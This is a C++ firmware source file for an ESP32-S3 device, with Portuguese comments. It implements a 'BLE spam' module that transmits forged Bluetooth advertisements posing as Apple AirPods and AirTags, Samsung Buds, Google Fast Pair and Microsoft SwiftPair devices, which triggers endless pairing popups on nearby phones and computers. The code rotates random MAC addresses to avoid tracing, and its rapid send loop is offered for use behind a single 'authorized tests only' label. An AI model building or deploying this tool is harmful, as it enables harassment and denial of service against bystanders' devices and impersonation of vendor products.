#include "modules/blespam/ble_spam.h"
#include "hal/input_encoder.h"
#include "hal/power_pmu.h"
#include "hal/logger.h"
#include "ui/display_ui.h"
#include <NimBLEDevice.h>
#include <esp_random.h>
#include <esp_wifi.h>
#include <WiFi.h>
#include <vector>
#include <string>

// Funcao do host NimBLE para setar o endereco BLE aleatorio ativo (nao exportada
// publicamente pelo wrapper NimBLEDevice, mas linkada na lib host do NimBLE).
extern "C" int ble_hs_id_set_rnd(const uint8_t* rnd_addr);

namespace {
constexpr uint8_t kAddrTypeRandom = 0x01;
constexpr uint8_t kAddrTypePublic = 0x00;

enum class SpamMode : uint8_t { Apple = 0, Samsung, Google, MicrosoftSwift, All, Count };

const char* modeName(SpamMode m) {
    switch (m) {
        case SpamMode::Apple: return "Apple (AirPods/AirTag)";
        case SpamMode::Samsung: return "Samsung (Buds/Watch)";
        case SpamMode::Google: return "Google Fast Pair (Android)";
        case SpamMode::MicrosoftSwift: return "Microsoft SwiftPair (Win)";
        case SpamMode::All: return "TODOS (Combo Rotativo)";
        default: return "?";
    }
}

uint32_t gPacketsSent = 0;

void rotateRandomAddress() {
    uint8_t mac[6];
    esp_fill_random(mac, 6);
    mac[0] = (mac[0] & 0xFE) | 0x02; // random static, big-endian
    uint8_t le[6] = { (uint8_t)(mac[5] | 0xC0), mac[4], mac[3], mac[2], mac[1], mac[0] };
    ble_hs_id_set_rnd(le);
}

std::string buildApplePayload() {
    static const uint16_t kDeviceIds[] = { 0x0E20, 0x1420, 0x0055 }; // AirPods Pro / Pro2 / AirTag
    uint16_t id = kDeviceIds[random(0, 3)];
    uint8_t prefix = 0x07; // popup normal (0x01 = "Not Your Device")
    uint8_t buf[31];
    uint8_t i = 0;
    buf[i++] = 0x1E; buf[i++] = 0xFF; buf[i++] = 0x4C; buf[i++] = 0x00;
    buf[i++] = 0x07; buf[i++] = 0x19; buf[i++] = prefix;
    buf[i++] = (uint8_t)(id >> 8); buf[i++] = (uint8_t)id;
    buf[i++] = 0x55; esp_fill_random(&buf[i], 3); i += 3;   // status + bateria
    buf[i++] = 0x00; buf[i++] = 0x00;                       // cor + reservado
    esp_fill_random(&buf[i], 16); i += 16;                  // payload cifrado (sempre aleatorio)
    return std::string((const char*)buf, i);
}

std::string buildSamsungPayload() {
    uint8_t buf[28];
    uint8_t r = (uint8_t)random(0, 256);
    uint8_t g = (uint8_t)random(0, 256);
    uint8_t b = (uint8_t)random(0, 256);
    uint8_t preset[] = {
        27, 0xFF, 0x75, 0x00, 0x42, 0x09, 0x81, 0x02, 0x14, 0x15, 0x03, 0x21, 0x01, 0x09,
        r, g, 0x01, b, 0x06, 0x3C, 0x94, 0x8E, 0x00, 0x00, 0x00, 0x00, 0xC7, 0x00
    };
    memcpy(buf, preset, sizeof(preset));
    return std::string((const char*)buf, sizeof(preset));
}

std::string buildGoogleFastPairPayload() {
    static const uint8_t kModelIds[][3] = {
        { 0x41, 0xFE, 0x92 }, // modelos publicos de exemplo rotativos
        { 0x82, 0x4A, 0xF6 },
        { 0x0C, 0x1F, 0xA0 }
    };
    const uint8_t* m = kModelIds[random(0, 3)];
    uint8_t buf[] = {
        0x03, 0x03, 0x2C, 0xFE,
        0x06, 0x16, 0x2C, 0xFE, m[0], m[1], m[2],
        0x02, 0x0A, 0x00
    };
    return std::string((const char*)buf, sizeof(buf));
}

std::string buildSwiftPairPayload() {
    static const char* kNames[] = { "Surface Earbuds", "Microsoft Mouse", "Xbox Wireless" };
    const char* name = kNames[random(0, 3)];
    uint8_t len = (uint8_t)strlen(name);
    uint8_t buf[32];
    uint8_t i = 0;
    buf[i++] = (uint8_t)(6 + len);
    buf[i++] = 0xFF; buf[i++] = 0x06; buf[i++] = 0x00;
    buf[i++] = 0x03; buf[i++] = 0x00; buf[i++] = 0x80;
    memcpy(buf + i, name, len);
    i += len;
    return std::string((const char*)buf, i);
}

std::string buildPayloadFor(SpamMode m) {
    switch (m) {
        case SpamMode::Apple: return buildApplePayload();
        case SpamMode::Samsung: return buildSamsungPayload();
        case SpamMode::Google: return buildGoogleFastPairPayload();
        case SpamMode::MicrosoftSwift: return buildSwiftPairPayload();
        default: return buildApplePayload();
    }
}

void runSpamLoop(SpamMode mode) {
    // BLE e WiFi dividem o mesmo radio 2.4 GHz no ESP32-S3: se o modulo WiFi
    // foi usado antes, derruba e desinicializa para o controlador BLE achar
    // o heap interno limpo (senao o primeiro advertise() pode crashar).
    WiFi.mode(WIFI_OFF);
    esp_wifi_stop();
    esp_wifi_deinit();

    NimBLEDevice::init("");
    NimBLEDevice::setOwnAddrType(kAddrTypeRandom);
    rotateRandomAddress();

    NimBLEAdvertising* adv = NimBLEDevice::getAdvertising();
    NimBLEAdvertisementData scanResp; // vazio, Apple/Samsung ocupam todo espaco em adv data

    gPacketsSent = 0;
    uint8_t rrIdx = 0; // indice do modo rotativo em SpamMode::All
    constexpr SpamMode kRotation[] = { SpamMode::Apple, SpamMode::Samsung, SpamMode::Google, SpamMode::MicrosoftSwift };

    auto renderStatus = [&]() {
        DisplayUI::drawInfoBox("BLE SPAM ATIVO", {
            String("Modo: ") + modeName(mode),
            "Pacotes enviados: " + String(gPacketsSent),
            "",
            "ATENCAO: so para testes autorizados!",
            "Back: Parar"
        }, "Back: Parar Spam");
    };
    renderStatus();

    uint32_t lastUiMs = millis();
    while (true) {
        PowerPmu::feedWatchdog();
        InputEvent ev = InputEncoder::poll();
        if (ev == InputEvent::Back) break;
        if (ev == InputEvent::ComboLauncher) {
            NimBLEDevice::setOwnAddrType(kAddrTypePublic);
            NimBLEDevice::deinit(true);
            PowerPmu::returnToLauncher();
        }

        SpamMode current = mode;
        if (mode == SpamMode::All) {
            current = kRotation[rrIdx];
            rrIdx = (rrIdx + 1) % 4;
        }

        NimBLEAdvertisementData advData;
        std::string payload = buildPayloadFor(current);
        advData.addData((const uint8_t*)payload.data(), payload.size());

        adv->stop();
        adv->setAdvertisementData(advData);
        adv->setScanResponseData(scanResp);
        adv->start();
        delay(5);
        adv->stop();
        gPacketsSent++;

        if ((gPacketsSent % 6) == 0) rotateRandomAddress();
        if ((millis() - lastUiMs) > 400) {
            lastUiMs = millis();
            renderStatus();
        }
        delay(5);
    }

    // Restaura endereco publico ANTES do deinit, senao o resto do firmware
    // fica com BLE quebrado ate reboot.
    NimBLEDevice::setOwnAddrType(kAddrTypePublic);
    NimBLEDevice::deinit(true);
    Logger::info("BLESPAM", "Spam encerrado, " + String(gPacketsSent) + " pacotes enviados");
}
} // namespace

void BleSpam::runMenu() {
    const std::vector<String> items = {
        modeName(SpamMode::All),
        modeName(SpamMode::Apple),
        modeName(SpamMode::Samsung),
        modeName(SpamMode::Google),
        modeName(SpamMode::MicrosoftSwift),
    };
    int sel = 0;
    DisplayUI::drawListScreen("BLE SPAM (ADV POPUP)", items, sel);

    while (true) {
        PowerPmu::feedWatchdog();
        InputEvent ev = InputEncoder::poll();
        if (ev == InputEvent::Back) break;
        if (ev == InputEvent::ComboLauncher) PowerPmu::returnToLauncher();
        if (ev == InputEvent::Down && sel + 1 < (int)items.size()) {
            sel++;
            DisplayUI::drawListScreen("BLE SPAM (ADV POPUP)", items, sel);
        } else if (ev == InputEvent::Up && sel > 0) {
            sel--;
            DisplayUI::drawListScreen("BLE SPAM (ADV POPUP)", items, sel);
        } else if (ev == InputEvent::Select) {
            // sel 0 = All; sel 1..4 mapeiam para Apple..MicrosoftSwift
            SpamMode chosen = (sel == 0) ? SpamMode::All : static_cast<SpamMode>(sel - 1);
            runSpamLoop(chosen);
            DisplayUI::drawListScreen("BLE SPAM (ADV POPUP)", items, sel);
        }
        delay(15);
    }
}
